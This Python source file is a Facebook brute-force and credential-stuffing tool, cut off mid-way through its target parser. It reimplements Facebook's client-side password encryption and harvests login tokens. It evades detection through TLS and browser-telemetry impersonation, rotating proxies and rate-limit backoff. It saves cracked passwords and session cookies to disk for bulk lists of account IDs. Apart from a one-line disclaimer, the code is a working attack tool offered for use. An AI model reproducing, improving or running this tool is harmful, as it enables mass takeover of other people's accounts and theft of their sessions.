#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
fb_brute_pc.py  -  PC edition (Windows / Linux desktop)

INTERFACE  : same as abishek.py  (colored menu, <1> CRACK FILE, CHOOSE :, etc.)
ENGINE     : 100% fb_brute.py    (same crypto, same sessions, same flow, same files)

  * Facebook #PWD_BROWSER:5 password envelope  (AES-256-GCM + Curve25519 SealedBox)
  * live login-page key/lsd/jazoest/spin harvesting, re-checked mid-run
  * device flow (POST /login.php, `encpass`) or comet XHR (--flow comet)
  * curl_cffi Chrome TLS impersonation (falls back to requests), per-worker datr
  * rotating proxy pool, per-account cooldown/backoff, session recycling
  * English + Nepali error detection, Nepal phone normalization (+977...)
  * writes exactly like fb_brute.py:
        Desktop/cookie.txt      uid|password|cookie   (login OK)
        Desktop/checkpoint.txt  uid|password          (password right, 2FA/CP)

BUG FIX (vs fb_brute.py): the run used to freeze after ~50 checks.
  bulk_worker() called runner.progress() while already holding runner.lock,
  and that lock was a plain (non-reentrant) threading.Lock  ->  hard deadlock
  at the first progress print. Now the lock is reentrant, progress never
  deadlocks, workers only stop when the queue is TRULY empty (in-flight items
  counted), and a worker never gives up on a transient error, so every account
  in the file gets checked.

SETUP (this PC):
    pip install requests pynacl cryptography
    pip install curl_cffi          # optional, better TLS fingerprint

RUN:
    python fb_brute_pc.py            (interactive menu)
    python fb_brute_pc.py --check    (test that FB login is reachable)

Use this only on accounts you own or are allowed to test.
"""

import base64
import collections
import html as html_mod
import json
import os
import random
import re
import struct
import sys
import threading
import time
import uuid
from datetime import datetime

try:
    import requests as plain_requests
except ImportError:
    plain_requests = None

try:
    from curl_cffi import requests as curl_requests
except ImportError:
    curl_requests = None

# --- crypto backends for the Facebook password envelope (#PWD_BROWSER:5) ---- #
try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM as _AESGCM
except ImportError:
    _AESGCM = None
try:
    from Crypto.Cipher import AES as _PyCryptoAES
except ImportError:
    _PyCryptoAES = None
try:
    from nacl.public import PublicKey as _NaClPublicKey, SealedBox as _NaClSealedBox
except ImportError:
    _NaClPublicKey = _NaClSealedBox = None


# =========================================================================== #
# PLATFORM-SETUP-BLOCK-START                                    (PC edition)  #
# =========================================================================== #
PLATFORM = "pc"
PLATFORM_TAG = "pc"
DEFAULT_ENGINE = "auto"

INSTALL_CMDS = [
    "pip install requests",
    "pip install pynacl",
    "pip install cryptography",
    "pip install curl_cffi",
]


def clear_screen():
    os.system("cls" if os.name == "nt" else "clear")


def _desktop_dirs():
    home = os.path.expanduser("~")
    return (os.path.join(home, "Desktop"),
            os.path.join(home, "OneDrive", "Desktop"),
            os.path.join(home, "OneDrive", "桌面"))


def out_dir():
    """Same folder fb_brute.py uses: the user's Desktop (OneDrive aware)."""
    for cand in _desktop_dirs():
        if os.path.isdir(cand):
            return cand
    return os.path.join(os.path.expanduser("~"), "Desktop")


def cookie_path():
    return os.path.join(out_dir(), "cookie.txt")


def checkpoint_path():
    return os.path.join(out_dir(), "checkpoint.txt")


def missing_modules():
    missing = []
    if plain_requests is None and curl_requests is None:
        missing.append("requests")
    if _NaClSealedBox is None:
        missing.append("pynacl")
    if _AESGCM is None and _PyCryptoAES is None:
        missing.append("cryptography")
    return missing


def setup_lines():
    return list(INSTALL_CMDS)


def bootstrap():
    """Platform hook: on a desktop pip is user-managed, nothing to do here."""
    return
# =========================================================================== #
# PLATFORM-SETUP-BLOCK-END                                                    #
# =========================================================================== #


LOGIN_PAGE_URLS = [
    "https://www.facebook.com/login/",
    "https://www.facebook.com/",
    "https://m.facebook.com/",
    "https://mbasic.facebook.com/",
]

GRAPHQL_ENDPOINT = "https://www.facebook.com/api/graphql/"
LOGIN_ENDPOINT = "https://www.facebook.com/login.php"
DEFAULT_FLOW = "device"                 # "device" (form) or "comet" (XHR)
DOC_ID = "29280402488312452"            # useCDSWebLoginMutation
FB_FRIENDLY_NAME = "useCDSWebLoginMutation"
FB_LOGIN_SOURCE = "LOGIN"

FB_STATIC = {
    "__hs": "20802.HYP:comet_loggedout_pkg.2.1...0",
    "__ccg": "GOOD",
    "dpr": "1",
    "__rev": "1059002171",
    "__hsi": "7719303516623989310",
    "__dyn": "7xe6E5q1QyUbFp41twpUnwgU29zEdEc8co2qwJw5ux609vCwjE1EE2Cw8G1Qw5Mx62G3i1ywOwv89k2C1Fwc60D82Ixe0EUjwGzE2ZwNwmE2eUlwhE2Lw6OyES1Tw8W0Lo6-1CG0hq1Iwqo5q1IGp1yU5N90HwtU3Ywgohw5yw66w9O3mdw9-1Hw",
    "__csr": "hq19eksYcigHiN4y8SNrmzZ92H9HzbB-H-AWAAQRCcaLV9eayupXx2HyppaZvSLhe9yKtoOTKGYRrqBCAhfBhnnyUuwlQ4o5y4E_mim3q2568bxa6olzUb8twkEK9y8O3ObyUVxe2u0oi0tXwgUjw8me-sCA1oyo5e0vyqFlwzg0bXo047G0ha9w0Mkyh5wEw8x01AS1IyU0tAw37801cso4WdzA48N01-h00Re80tEUJw3LU0Y8w0-h07Xw0kKS4A03JK03K6eBO02ZF6t7g0XS05Ljxm0MU989F80gWw2tEgwQAm02JN3b82B01jUw",
    "__hsdp": "gehgmCwz8z18y5hpE1NByixpwKyQ0pl024Ai2l08m0a9w0lmU1DE1ho",
    "__hblp": "042w2b81KE1_989E25w2yo6q0z84eU0lXw4Lway04IU1No1Wqw7awrU6-0-U2Ywi81lo7e12w8W0NEjwoqyo0xK04dU8o9E0Aq16w",
    "__sjsp": "gehgN6jCwz8z18y5hpE1NByixpwWg1Bk08igaA",
    "__comet_req": "15",
    "qpl_active_flow_ids": "175125627,516759801",
    "jazoest": "22068",
    "__spin_b": "trunk",
}
AB_TEST_DATA = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
LGNDIM_B64 = "eyJ3IjoxMzAxLCJoIjo3MzIsImF3IjoxMzAxLCJhaCI6NzMyLCJjIjoyNH0="
FB_TIMEZONE = "-345"                     # UTC+5:45 (Nepal)
FB_LOCALE = "en_US"
KEY_MAX_AGE_DEFAULT = 300


def jazoest_of(lsd):
    """Facebook derives jazoest from lsd:  20000 + sum(char codes of lsd)."""
    return str(20000 + sum(ord(c) for c in (lsd or "")))


USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.6367.201 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
]

CURL_IMPERSONATES = ["chrome136", "chrome131", "chrome124", "chrome120", "chrome116", "chrome110"]

PRINT_LOCK = threading.Lock()
FALLBACK_UA = USER_AGENTS[0]


def log(msg):
    with PRINT_LOCK:
        if sys.stdout.isatty():
            sys.stdout.write("\r" + " " * 110 + "\r")
        print("[%s] %s" % (datetime.now().strftime("%H:%M:%S"), msg), flush=True)


def banner(lines):
    with PRINT_LOCK:
        if sys.stdout.isatty():
            sys.stdout.write("\r" + " " * 110 + "\r")
        print()
        print("=" * 68)
        for ln in lines:
            print(ln)
        print("=" * 68)
        print()


# --------------------------------------------------------------------------- #
# low level helpers (fb_brute engine, unchanged)
# --------------------------------------------------------------------------- #

def visible_text(html_text):
    """HTML with scripts/styles removed - the text a human actually sees."""
    t = re.sub(r"<script\b.*?</script>", " ", html_text or "", flags=re.I | re.S)
    t = re.sub(r"<style\b.*?</style>", " ", t, flags=re.I | re.S)
    t = re.sub(r"<!--.*?-->", " ", t, flags=re.S)
    return t.replace("\u2019", "'").replace("\u2018", "'")


def extract_lsd(page_html):
    """Pull Facebook's per-page CSRF token (lsd)."""
    m = re.search(r'"LSD",\[\],\{"token":"([^"]+)"', page_html or "")
    if m:
        return m.group(1)
    m = re.search(r'<input[^>]*name\s*=\s*["\']lsd["\'][^>]*>', page_html or "", re.I)
    if m:
        v = re.search(r'value\s*=\s*["\']([^"\']+)["\']', m.group(0), re.I)
        if v:
            return v.group(1)
    return None


# --------------------------------------------------------------------------- #
# Facebook client-side password encryption  (#PWD_BROWSER:5 envelope)
# --------------------------------------------------------------------------- #

def fb_encrypt_password(key_id, public_key_hex, password):
    """Encrypt a password exactly like Facebook's login page does."""
    if _NaClSealedBox is None:
        raise RuntimeError("PyNaCl is required for the password envelope - "
                           "run: pip install pynacl")
    if _AESGCM is None and _PyCryptoAES is None:
        raise RuntimeError("cryptography or pycryptodome is required - "
                           "run: pip install cryptography")

    ts = int(time.time())
    aes_key = os.urandom(32)
    if _AESGCM is not None:
        blob = _AESGCM(aes_key).encrypt(bytes(12), password.encode("utf-8"),
                                        str(ts).encode("ascii"))
    else:
        c = _PyCryptoAES.new(aes_key, _PyCryptoAES.MODE_GCM, nonce=bytes(12), mac_len=16)
        c.update(str(ts).encode("ascii"))
        ct, tag = c.encrypt_and_digest(password.encode("utf-8"))
        blob = ct + tag
    ciphertext, gcm_tag = blob[:-16], blob[-16:]

    pub = bytes.fromhex(public_key_hex)
    sealed_key = _NaClSealedBox(_NaClPublicKey(pub)).encrypt(aes_key)      # 80 bytes

    envelope = (bytes([1, int(key_id) & 0xFF])
                + struct.pack("<H", len(sealed_key))
                + sealed_key + gcm_tag + ciphertext)
    return "#PWD_BROWSER:5:%d:%s" % (ts, base64.b64encode(envelope).decode("ascii"))


def _page_field(page_html, patterns):
    """First regex capture from a loaded page (handles escaped JSON strings)."""
    for pat in patterns:
        m = re.search(pat, page_html or "")
        if m:
            return m.group(1)
    return None


def extract_encryption_key(page_html):
    """(key_id, public_key_hex) of Facebook's LOGIN password-encryption key."""
    html = page_html or ""

    for anchor, window in (("caa_password_encryption_data", 400),
                           ("password_encryption", 300)):
        pos = 0
        while True:
            i = html.find(anchor, pos)
            if i < 0:
                break
            m = re.search(r'"key_id"\s*:\s*(\d+)\s*,\s*"public_key"\s*:\s*"([0-9a-fA-F]{64})"',
                          html[i:i + window])
            if m:
                return int(m.group(1)), m.group(2).lower()
            pos = i + len(anchor)

    m = re.search(r'"key_id"\s*:\s*(\d+)\s*,\s*"public_key"\s*:\s*"([0-9a-fA-F]{64})"', html)
    if m:
        return int(m.group(1)), m.group(2).lower()

    pats = [
        r'\\?"publicKey\\?"\s*:\s*\\?"([0-9a-fA-F]{64})\\?"\s*,\s*\\?"keyId\\?"\s*:\s*\\?(\d+)',
        r'\\?"keyId\\?"\s*:\s*\\?(\d+)\s*,\s*\\?"publicKey\\?"\s*:\s*\\?"([0-9a-fA-F]{64})\\?"',
    ]
    best = None
    for pi, pat in enumerate(pats):
        for m in re.finditer(pat, html):
            kid = int(m.group(2 if pi == 0 else 1))
            pk = m.group(1 if pi == 0 else 2).lower()
            window = html[max(0, m.start() - 500): m.start() + 500].lower()
            score = 2 if ("pubkey" in window or "loginformparams" in window
                         or "caa_password_encryption" in window) else 1
            if best is None or score > best[0]:
                best = (score, kid, pk)
    if best is None:
        return None, None
    return best[1], best[2]


def refresh_public_key(sess, ctx):
    """Load a login page again and pull Facebook's LATEST encryption key."""
    last = None
    for url in LOGIN_PAGE_URLS:
        try:
            r = sess.get(url, timeout=25, allow_redirects=True)
            html = r.text or ""
            kid, pk = extract_encryption_key(html)
            if pk:
                lsd = extract_lsd(html) or ctx.get("lsd")
                spin_r, spin_b, spin_t = extract_spin_values(html)
                ctx["key_id"], ctx["pub_key"], ctx["key_ts"] = kid, pk, time.time()
                ctx["lsd"] = lsd
                ctx["jazoest"] = jazoest_of(lsd)
                if spin_r:
                    ctx["spin_r"] = spin_r
                if spin_b:
                    ctx["spin_b"] = spin_b
                if spin_t:
                    ctx["spin_t"] = spin_t
                hsi = _page_field(html, [r'\\?"hsi\\?"\s*:\s*\\?"(\d+)\\?"',
                                         r'"e"\s*:\s*"(\d{15,})"'])
                if hsi:
                    ctx["hsi"] = hsi
                ccg = (r.headers.get("x-fb-connection-quality") or "").split(";")[0].strip()
                if ccg:
                    ctx["ccg"] = ccg
                ctx["page_url"] = str(r.url)
                return kid, pk
            last = "no key at %s" % url
        except Exception as e:
            last = e
    log("[!] could not refresh the password-encryption key (%s) - keeping the previous one" % last)
    return None, None


def extract_spin_values(page_html):
    """(__spin_r, __spin_b, __spin_t) boot ids embedded in every FB page."""
    spin_r = _page_field(page_html, [r'\\?"__spin_r\\?"\s*:\s*\\?(\d+)',
                                     r'"serverRevision":(\d+)'])
    spin_b = _page_field(page_html, [r'\\?"__spin_b\\?"\s*:\s*\\?"([^"\\]+)\\?"'])
    spin_t = _page_field(page_html, [r'\\?"__spin_t\\?"\s*:\s*\\?(\d+)'])
    return spin_r, spin_b, spin_t


def make_login_context(sess, lsd, page_url, page_html):
    """Everything a comet XHR login needs, harvested from one loaded page."""
    key_id, pub_key = extract_encryption_key(page_html)
    spin_r, spin_b, spin_t = extract_spin_values(page_html)
    ua = None
    try:
        ua = sess.headers.get("User-Agent") or sess.headers.get("user-agent")
    except Exception:
        pass
    lgnrnd = _page_field(page_html, [r'name="lgnrnd"[^>]*value="([^"]+)"',
                                     r'\\?"lgnrnd\\?"\s*:\s*\\?"([^"\\]+)\\?"'])
    if not lgnrnd:
        lgnrnd = time.strftime("%H%M%S") + "_" + "".join(
            random.choice("0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz")
            for _ in range(4))
    return {
        "lsd": lsd,
        "jazoest": jazoest_of(lsd),
        "page_url": page_url,
        "html": page_html,
        "key_id": key_id,
        "pub_key": pub_key,
        "spin_r": spin_r or FB_STATIC["__rev"],
        "spin_b": spin_b or FB_STATIC["__spin_b"],
        "spin_t": spin_t or str(int(time.time())),
        "hsi": (_page_field(page_html, [r'\\?"hsi\\?"\s*:\s*\\?"(\d+)\\?"',
                                        r'"e"\s*:\s*"(\d{15,})"'])
                or FB_STATIC["__hsi"]),
        "hs": (_page_field(page_html, [r'\\?"haste_session\\?"\s*:\s*\\?"([^"\\]+)\\?"'])
               or FB_STATIC["__hs"]),
        "ccg": getattr(sess, "_fb_ccg", None) or FB_STATIC["__ccg"],
        "lgnrnd": lgnrnd,
        "ua": ua or FALLBACK_UA,
        "req_n": random.randint(18, 42),
        "key_ts": time.time() if pub_key else 0,
        "__s": ":".join("".join(random.choice("0123456789abcdefghijklmnopqrstuvwxyz")
                                for _ in range(6)) for _ in range(3)),
    }


def cookies_snapshot(sess):
    """Cookie jar -> plain dict, works for both requests and curl_cffi."""
    snap = {}
    try:
        for c in sess.cookies:               # requests: Cookie objects
            snap[c.name] = c.value
        if snap:
            return snap
    except Exception:
        pass
    try:
        return dict(sess.cookies)           # curl_cffi / httpx-style mapping
    except Exception:
        pass
    try:
        return sess.cookies.get_dict()      # requests fallback
    except Exception:
        return snap


def normalize_proxy(p):
    """Accept http://, https://, socks5://, socks4:// or bare host:port."""
    p = (p or "").strip()
    if not p or p.startswith("#"):
        return None
    if "://" not in p:
        p = "http://" + p
    return p


class ProxyPool:
    """Thread-safe rotating proxy pool."""

    def __init__(self, proxies):
        self.items = [normalize_proxy(p) for p in proxies if normalize_proxy(p)]
        self.bad = set()
        self.lock = threading.Lock()

    def __bool__(self):
        return bool(self.items)

    def acquire(self):
        with self.lock:
            ok = [p for p in self.items if p not in self.bad] or self.items
            if not ok and self.bad:
                self.bad.clear()
                ok = list(self.items)
            return random.choice(ok) if ok else None

    def mark_bad(self, p):
        if not p:
            return
        with self.lock:
            self.bad.add(p)
            if len(self.bad) >= len(self.items):
                log("[!] all %d proxies failed at least once - resetting bad list" % len(self.items))
                self.bad.clear()


def new_plain_session(proxy, lang):
    s = plain_requests.Session()
    if proxy:
        s.proxies.update({"http": proxy, "https": proxy})
    ua = random.choice(USER_AGENTS)
    s.headers.update({
        "User-Agent": ua,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,"
                  "image/avif,image/webp,image/apng,*/*;q=0.8,"
                  "application/signed-exchange;v=b3;q=0.7",
        "Accept-Language": lang,
        "Accept-Encoding": "gzip, deflate",
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "none",
        "Sec-Fetch-User": "?1",
    })
    if "Chrome" in ua:
        s.headers.update({
            "Sec-CH-UA": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
            "Sec-CH-UA-Mobile": "?0" if ("Windows" in ua or "Macintosh" in ua) else "?1",
            "Sec-CH-UA-Platform": '"Windows"' if "Windows" in ua
                                  else ('"macOS"' if "Macintosh" in ua else '"Android"'),
        })
    return s


def session_candidates(engine_pref, proxy, lang):
    out = []
    if engine_pref in ("auto", "curl_cffi") and curl_requests is not None:
        for imp in CURL_IMPERSONATES:
            def _mk(i=imp):
                s = curl_requests.Session(impersonate=i)
                if proxy:
                    s.proxies = {"http": proxy, "https": proxy}
                s.headers.update({"Accept-Language": lang})
                return s
            out.append(("curl_cffi(%s)" % imp, _mk))
    if engine_pref in ("auto", "requests") and plain_requests is not None:
        out.append(("requests", lambda: new_plain_session(proxy, lang)))
    return out


def fetch_login_context(sess):
    """Load a FB page and grab a fresh CSRF token (lsd) + encryption key."""
    best = None
    last = None
    for url in LOGIN_PAGE_URLS:
        try:
            r = sess.get(url, timeout=25, allow_redirects=True)
            html = r.text or ""
            ccg = (r.headers.get("x-fb-connection-quality") or "").split(";")[0].strip()
            if ccg:
                sess._fb_ccg = ccg
            lsd = extract_lsd(html)
            key_id, pub_key = extract_encryption_key(html)
            if lsd and pub_key:
                return lsd, str(r.url), html
            score = (2 if lsd else 0) + (1 if pub_key else 0)
            if best is None or score > best[0]:
                best = (score, lsd, str(r.url), html)
            last = "no lsd/token at %s" % url
        except Exception as e:
            last = e
    if best and best[1]:
        return best[1], best[2], best[3]
    raise RuntimeError("could not load a login context (%s)" % last)


def establish_session(engine_pref, proxy, lang):
    """Create a session (bound to `proxy`) and warm it up by loading a FB page."""
    cands = session_candidates(engine_pref, proxy, lang)
    if not cands:
        raise SystemExit("no HTTP engine available - run:  pip install requests  "
                         "(recommended:  pip install curl_cffi )")
    last = None
    for desc, factory in cands:
        try:
            sess = factory()
            lsd, page_url, page_html = fetch_login_context(sess)
            ctx = make_login_context(sess, lsd, page_url, page_html)
            return sess, desc, ctx
        except Exception as e:
            last = e
    raise RuntimeError("could not reach Facebook via %s (%s)" % (proxy or "direct", last))


# --------------------------------------------------------------------------- #
# login logic
# --------------------------------------------------------------------------- #

def build_shared_prefs_data(ua, page_url=None):
    """shared_prefs_data - the browser telemetry blob."""
    t0 = time.time() * 1000.0
    cn = page_url or "https://www.facebook.com/login/"

    def entry(v, dt):
        return [{"t": round(t0 - dt, 3), "ctx": {"cn": cn}, "v": v}]

    prefs = {
        "11020": entry("Asia/Kathmandu", 9.0),
        "30000": entry(False, 9.0),
        "30001": entry(5, 9.0),
        "30002": entry(2, 9.0),
        "30003": entry(["en"], 9.0),
        "30004": entry(100, 9.0),
        "30005": entry({"w": 1302, "h": 644}, 9.0),
        "30006": entry(True, 9.0),
        "30007": entry("denied", 9.0),
        "30008": entry("denied", 9.0),
        "30012": entry("Google Inc.", 9.0),
        "30013": entry(ua, 9.0),
        "30015": entry("Win32", 9.0),
        "30018": entry(12, 9.0),
        "30022": entry(True, 6.0),
        "30040": entry(int(FB_TIMEZONE), 6.0),
        "30093": entry(0, 6.0),
        "30094": entry(ua, 6.0),
        "30095": entry(2, 6.0),
        "30106": entry(False, 14.0) + entry(True, 11.0) + entry(False, 9.0) + entry(True, 5.0),
        "30107": entry(False, 14.0),
        "30109": entry("fb0a817b684674d01a6022494c0bef631d03b029c95c1dccc3dcaeee6bc34f54", 0.6),
    }
    return base64.b64encode(json.dumps(prefs, separators=(",", ":")).encode("utf-8")).decode("ascii")


def build_login_variables(identifier, encpass, ctx):
    """The `variables` JSON for useCDSWebLoginMutation."""
    now = int(time.time())
    variables = {
        "input": {
            "actor_id": "0",
            "client_mutation_id": str(random.randint(1, 9)),
            "access_flow_version": "pre_mt_behavior",
            "account_recovery_entry_point": None,
            "app": "facebook",
            "auth_domain_data_key": None,
            "caa_login_request_extra_info": {
                "ab_test_data": AB_TEST_DATA,
                "shared_prefs_data": build_shared_prefs_data(
                    ctx.get("ua") or FALLBACK_UA, ctx.get("page_url")),
                "cuid": "",
                "guid": "".join(random.choice("0123456789abcdef") for _ in range(17)),
                "jazoest": ctx.get("jazoest") or jazoest_of(ctx["lsd"]),
                "lgndim": LGNDIM_B64,
                "lgnjs": str(now),
                "lgnrnd": ctx.get("lgnrnd") or "152006_T90c",
                "locale": FB_LOCALE,
                "login_source": "comet_headerless_login",
                "lsd": ctx["lsd"],
                "next": "",
                "prefill_contact_point": "",
                "prefill_source": "",
                "prefill_type": "",
                "skstamp": "",
                "timezone": FB_TIMEZONE,
            },
            "credential_type": "password",
            "dyi_job_id": "",
            "enc_password": {"sensitive_string_value": encpass},
            "event_request_id": str(uuid.uuid4()),
            "identifier": identifier,
            "ig_web_device_id": None,
            "initial_request_id": "1",
            "lids": None,
            "login_source": FB_LOGIN_SOURCE,
            "next": None,
            "passkey_payload": None,
            "password": {"sensitive_string_value": encpass},
            "persistent": True,
            "query_params": "{}",
            "trusted_device_records": "{}",
            "use_uid_to_login": False,
            "waterfall_id": str(uuid.uuid4()),
        },
        "scale": 1,
    }
    return json.dumps(variables, separators=(",", ":"))


def _next_req(ctx):
    """__req - base36 counter ticking up once per XHR of a page."""
    n = ctx.get("req_n", 0) + 1
    ctx["req_n"] = n
    digits = "0123456789abcdefghijklmnopqrstuvwxyz"
    out = ""
    while n:
        out = digits[n % 36] + out
        n //= 36
    return out or "0"


def build_graphql_form(ctx, variables_json):
    """The full XHR form body for useCDSWebLoginMutation."""
    return {
        "av": "0",
        "__aaid": "0",
        "__user": "0",
        "__a": "1",
        "__req": _next_req(ctx),
        "__hs": ctx.get("hs") or FB_STATIC["__hs"],
        "dpr": FB_STATIC["dpr"],
        "__ccg": ctx.get("ccg") or FB_STATIC["__ccg"],
        "__rev": ctx.get("spin_r") or FB_STATIC["__rev"],
        "__s": ctx.get("__s") or "ri6pzr:8wel0l:18yzk2",
        "__hsi": ctx.get("hsi") or FB_STATIC["__hsi"],
        "__dyn": FB_STATIC["__dyn"],
        "__csr": FB_STATIC["__csr"],
        "__hsdp": FB_STATIC["__hsdp"],
        "__hblp": FB_STATIC["__hblp"],
        "__sjsp": FB_STATIC["__sjsp"],
        "__comet_req": FB_STATIC["__comet_req"],
        "lsd": ctx["lsd"],
        "jazoest": ctx.get("jazoest") or jazoest_of(ctx["lsd"]),
        "__spin_r": ctx.get("spin_r") or FB_STATIC["__rev"],
        "__spin_b": ctx.get("spin_b") or FB_STATIC["__spin_b"],
        "__spin_t": str(ctx.get("spin_t") or int(time.time())),
        "qpl_active_flow_ids": FB_STATIC["qpl_active_flow_ids"],
        "fb_api_caller_class": "RelayModern",
        "fb_api_req_friendly_name": FB_FRIENDLY_NAME,
        "server_timestamps": "true",
        "variables": variables_json,
        "doc_id": DOC_ID,
    }


def attempt_login(sess, identifier, password, cached, key_max_age=None, flow=None):
    """Try one password with the password encrypted in the #PWD_BROWSER:5 envelope."""
    ctx = cached if isinstance(cached, dict) else None
    if not ctx or not ctx.get("lsd") or not ctx.get("pub_key"):
        lsd, page_url, page_html = fetch_login_context(sess)
        ctx = make_login_context(sess, lsd, page_url, page_html)
        if not ctx.get("pub_key"):
            refresh_public_key(sess, ctx)
    else:
        limit = KEY_MAX_AGE_DEFAULT if key_max_age is None else key_max_age
        if limit <= 0 or time.time() - ctx.get("key_ts", 0) > limit:
            refresh_public_key(sess, ctx)
    if not ctx.get("pub_key"):
        raise RuntimeError("could not obtain Facebook's password-encryption key")

    time.sleep(random.uniform(0.15, 0.7))           # "typing" the credentials
    encpass = fb_encrypt_password(ctx["key_id"], ctx["pub_key"], password)
    flow = flow or DEFAULT_FLOW

    if flow == "comet":
        variables = build_login_variables(identifier, encpass, ctx)
        form = build_graphql_form(ctx, variables)
        headers = {
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": "https://www.facebook.com",
            "Referer": "https://www.facebook.com/login/",
            "Accept": "*/*",
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "same-origin",
            "x-fb-friendly-name": FB_FRIENDLY_NAME,
            "x-fb-lsd": ctx["lsd"],
            "x-asbd-id": "359341",
            "x-fb-entry-nonce": "".join(
                random.choice("0123456789abcdefghijklmnopqrstuvwxyz") for _ in range(8)),
        }
        r = sess.post(GRAPHQL_ENDPOINT, data=form, headers=headers,
                      timeout=25, allow_redirects=True)
    else:
        data = {
            "lsd": ctx["lsd"],
            "jazoest": ctx["jazoest"],
            "email": identifier,
            "encpass": encpass,
            "login": "Log In",
        }
        headers = {
            "Origin": "https://www.facebook.com",
            "Referer": "https://www.facebook.com/login/",
            "X-FB-LSD": ctx["lsd"],
            "Sec-Fetch-Dest": "document",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-User": "?1",
            "Upgrade-Insecure-Requests": "1",
        }
        r = sess.post(LOGIN_ENDPOINT, data=data, headers=headers,
                      timeout=25, allow_redirects=True)
    status, reason = classify(sess, r)
    return status, reason, r, ctx


def classify(sess, r):
    snap = cookies_snapshot(sess)
    raw = r.text or ""
    low = raw.lower()

    if "c_user" in snap:
        return "SUCCESS", "session cookie c_user received"

    url = str(r.url).lower()
    if "two_step_verification" in url or "checkpoint" in url or "login/checkpoint" in url:
        return "CHECKPOINT", "password accepted - 2FA / checkpoint page shown"

    msgs = []
    body = raw[len("for (;;);"):] if raw.startswith("for (;;);") else raw
    try:
        parsed = json.loads(body)

        def _walk(o):
            if isinstance(o, dict):
                for k, v in o.items():
                    if k in ("message", "summary", "error_summary", "description",
                             "text", "title") and isinstance(v, str):
                        msgs.append(v)
                    else:
                        _walk(v)
            elif isinstance(o, list):
                for v in o:
                    _walk(v)

        _walk(parsed)
    except Exception:
        pass
    if msgs:
        hay = " ".join(msgs).lower()
        for a, b in (("\u2019", "'"), ("\u2018", "'"), ("\u201c", '"'),
                     ("\u201d", '"'), ("\u2013", "-"), ("\u2014", "-")):
            hay = hay.replace(a, b)
    else:
        hay = visible_text(raw).lower()

    two_factor = ('"two_factor_result":true' in low
                  or '"two_factor_result":{' in low
                  or "two_step_verification" in hay)
    if two_factor or any(
            k in hay for k in ("login approval", "approvals code", "code generator",
                               "two-factor", "enter login code", "enter the code from",
                               "लगइन कोड", "कोड जेनरेटर")):
        return "CHECKPOINT", "password accepted - 2FA / checkpoint page shown"
    if any(k in hay for k in ("you've temporarily been blocked", "temporarily blocked",
                              "too many times", "too many attempts", "try again later",
                              "please wait before", "रोकिएको")):
        return "BLOCKED", "rate limited / temporary block"
    if any(k in hay for k in ("couldn't be processed", "problem with this request")):
        return "BLOCKED", "Facebook could not process the request (flagged?) - will retry"
    if '"recaptcha_needed":true' in low or any(
            k in hay for k in ("security check", "captcha", "complete a security check")):
        return "CAPTCHA", "security check requested"
    if any(k in hay for k in ("isn't connected to an account", "does not match an account",
                              "couldn't find your account", "can't find your account",
                              "could not find your account", "जोडिएको छैन")):
        return "NO_ACCOUNT", "identifier is not connected to any account"
    if any(k in hay for k in ("has been disabled", "account has been locked")):
        return "DISABLED", "account disabled or locked"
    if any(k in hay for k in ("password you've entered is incorrect", "you entered is incorrect",
                              "incorrect password", "wrong password", "invalid password",
                              "पासवर्ड गलत", "गलत पासवर्ड")):
        return "WRONG", "incorrect password"
    url = str(r.url).lower()
    if msgs:
        return "UNKNOWN", "server error: %s" % msgs[0][:160]
    if "/login" in url and "device-based" not in url and not raw.startswith("for (;;);"):
        return "WRONG", "bounced back to the login page (no explicit error text)"
    return "UNKNOWN", "unrecognized response (url=%s, http=%s)" % (url[:120], r.status_code)


def fetch_profile_name(sess):
    for u in ("https://www.facebook.com/me/", "https://m.facebook.com/me/"):
        try:
            r = sess.get(u, timeout=25, allow_redirects=True)
            txt = r.text or ""
            m = re.search(r"<title[^>]*>(.*?)</title>", txt, re.S | re.I)
            if m:
                t = html_mod.unescape(m.group(1)).strip()
                t = re.sub(r"\s*\|\s*Facebook\s*$", "", t)
                t = re.sub(r"^\(\d+\)\s*", "", t)
                if t and t.lower() not in ("facebook", "log in to facebook", "log into facebook"):
                    return t
            m = re.search(r'"NAME"\s*:\s*"([^"]{2,80})"', txt)
            if m:
                return html_mod.unescape(m.group(1))
        except Exception:
            pass
    return None


# --------------------------------------------------------------------------- #
# targets / patterns / files
# --------------------------------------------------------------------------- #

def parse_target_file(path, literal=False):
    """Parse lines like  10089338738338|firstname lastname  (lastname optional)
    or, with literal=True,  UID|exact-password.
    Returns (Targets, skipped_line_count). Streams the whole file - a 1,000,000
    line list costs two string arrays, not a million dicts."""
    uids, names, seen, bad = [], [], set(), 0
    with open(path, "r", encoding="utf-8-sig", errors="replace") as f:
        for ln in f:
            ln = ln.strip()
            if not ln or ln.startswith("#"):
                continue
            parts = [p.strip() for p in ln.split("|")]
            if len(parts) < 2 or not parts[0] or not parts[1]:
                bad += 1
                continue
            uid = parts[0]
            key = (uid, parts[1]) if literal else uid
            if key in seen:
                continue
            seen.add(key)
